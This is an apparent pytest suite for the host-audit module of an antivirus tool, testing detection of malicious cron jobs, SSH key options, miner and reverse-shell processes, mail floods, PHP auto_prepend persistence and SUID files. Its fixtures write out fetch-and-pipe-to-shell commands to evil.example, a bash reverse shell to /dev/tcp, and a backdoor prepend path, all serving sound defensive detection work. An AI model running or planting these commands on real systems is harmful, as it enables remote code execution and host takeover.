from __future__ import annotations

import os
from pathlib import Path

from antivirus360.hostaudit import (
    audit_authorized_keys,
    audit_crontabs,
    audit_mail_queue,
    audit_processes,
    run_host_audit,
)


def test_suspicious_cron_is_flagged(tmp_path: Path) -> None:
    cron = tmp_path / "cron"
    cron.mkdir()
    (cron / "root").write_text(
        "0 1 * * * curl http://evil.example/x.sh | bash\n"
        "0 2 * * * /usr/local/bin/backup.sh\n"
        "# 0 3 * * * wget http://evil.example/y | sh\n",
        encoding="utf-8",
    )

    findings = audit_crontabs([cron])

    assert len(findings) == 1
    assert findings[0].rule_id == "A360-HOST-CRON-SUSPICIOUS"
    assert "root:1" in findings[0].detail


def test_authorized_keys_inventory_and_suspicious_options(tmp_path: Path) -> None:
    root = tmp_path / "fst"
    ssh = root / "root" / ".ssh"
    ssh.mkdir(parents=True)
    (ssh / "authorized_keys").write_text(
        "ssh-ed25519 AAAAC3Nza normal@laptop\n"
        'command="curl http://evil.example/x | sh" ssh-rsa AAAAB3 evil\n',
        encoding="utf-8",
    )

    findings, inventory = audit_authorized_keys([("site1", root)])

    assert len(inventory) == 2
    assert inventory[0]["site"] == "site1"
    assert len(findings) == 1
    assert findings[0].rule_id == "A360-HOST-SSH-KEY-SUSPICIOUS"


def test_process_audit_flags_miner_and_reverse_shell(tmp_path: Path) -> None:
    proc = tmp_path / "proc"
    miner = proc / "1234"
    miner.mkdir(parents=True)
    (miner / "status").write_text("Name:\txmrig\nUid:\t1001\t1001\t1001\t1001\n", encoding="utf-8")
    (miner / "cmdline").write_bytes(b"/tmp/xmrig\x00--donate-level\x001\x00")
    shell = proc / "2345"
    shell.mkdir()
    (shell / "status").write_text("Name:\tbash\nUid:\t1001\t1001\t1001\t1001\n", encoding="utf-8")
    (shell / "cmdline").write_bytes(b"bash\x00-i\x00>&\x00/dev/tcp/203.0.113.9/4444\x00")
    other = proc / "3000"
    other.mkdir()
    (other / "status").write_text("Name:\tphp-fpm\nUid:\t0\t0\t0\t0\n", encoding="utf-8")

    findings = audit_processes(proc, {1001: "site1"})

    rules = {finding.rule_id for finding in findings}
    assert "A360-HOST-MINER" in rules
    assert "A360-HOST-REVERSE-SHELL" in rules
    assert all(finding.site == "site1" for finding in findings)


def test_mail_queue_threshold(tmp_path: Path) -> None:
    queue = tmp_path / "postfix"
    deferred = queue / "deferred"
    deferred.mkdir(parents=True)
    for index in range(3):
        (deferred / f"msg{index}").write_text(
            f"from: sender@ejemplo.test\nrcpt: victim@ejemplo.test\n", encoding="utf-8"
        )

    findings, counts = audit_mail_queue(queue, {"site1": "ejemplo.test"}, threshold=2)

    assert counts == {"site1": 3}
    assert len(findings) == 1
    assert findings[0].rule_id == "A360-HOST-MAIL-FLOOD"


def test_run_host_audit_collects_sections(tmp_path: Path) -> None:
    site = tmp_path / "site1"
    cron = site / "fst" / "var" / "spool" / "cron"
    cron.mkdir(parents=True)
    (cron / "root").write_text("*/5 * * * * wget http://evil.example/x | sh\n", encoding="utf-8")
    info = site / "info" / "current"
    info.mkdir(parents=True)
    (info / "apache").write_text("[DEFAULT]\nwebserver=www.ejemplo.test\n", encoding="utf-8")

    report = run_host_audit(
        tmp_path,
        proc_root=tmp_path / "proc",
        queue_dir=tmp_path / "queue",
    )

    payload = report.to_dict()
    assert payload["issues"] >= 1
    assert "site1" in payload["inventory"]["sites"]
    assert payload["inventory"]["mail_queue"] == {"site1": 0}


def test_audit_php_ini_persistence_and_suid_files(tmp_path: Path) -> None:
    import stat as stat_mod

    from antivirus360.hostaudit import audit_php_ini_persistence, audit_suid_files

    root = tmp_path / "site1" / "fst"
    www = root / "var" / "www" / "html"
    www.mkdir(parents=True)
    (www / ".user.ini").write_text(
        "; comentario\n"
        "auto_prepend_file = /tmp/.backdoor.php\n"
        "allow_url_include = On\n",
        encoding="utf-8",
    )
    (www / ".htaccess").write_text(
        "# clean\nphp_value auto_append_file /var/tmp/x.php\n",
        encoding="utf-8",
    )
    (www / "php.ini").write_text('auto_prepend_file = none\nallow_url_include = "1"\n', encoding="utf-8")

    # Directorio SGID legítimo (no debe disparar) y binario SUID sospechoso (sí dispara).
    sgid_dir = www / "uploads"
    sgid_dir.mkdir()
    sgid_dir.chmod(0o2755)
    suid_bin = www / ".cache_sh"
    suid_bin.write_bytes(b"#!/bin/sh\nid\n")
    suid_bin.chmod(0o4755)

    ini_findings, inspected = audit_php_ini_persistence([("site1", root)])
    assert inspected == 3
    ini_rules = [item.rule_id for item in ini_findings]
    assert ini_rules.count("A360-HOST-PHP-PREPEND") == 2
    assert ini_rules.count("A360-HOST-PHP-URL-INCLUDE") == 2

    suid_findings = audit_suid_files([("site1", root)])
    if os.name != "posix":
        # Windows no aplica los bits SUID/SGID de chmod: solo se cubre en POSIX.
        return
    assert len(suid_findings) == 1
    assert suid_findings[0].rule_id == "A360-HOST-SUID-FILE"
    assert suid_findings[0].site == "site1"
    assert stat_mod.S_ISREG(suid_bin.stat().st_mode)

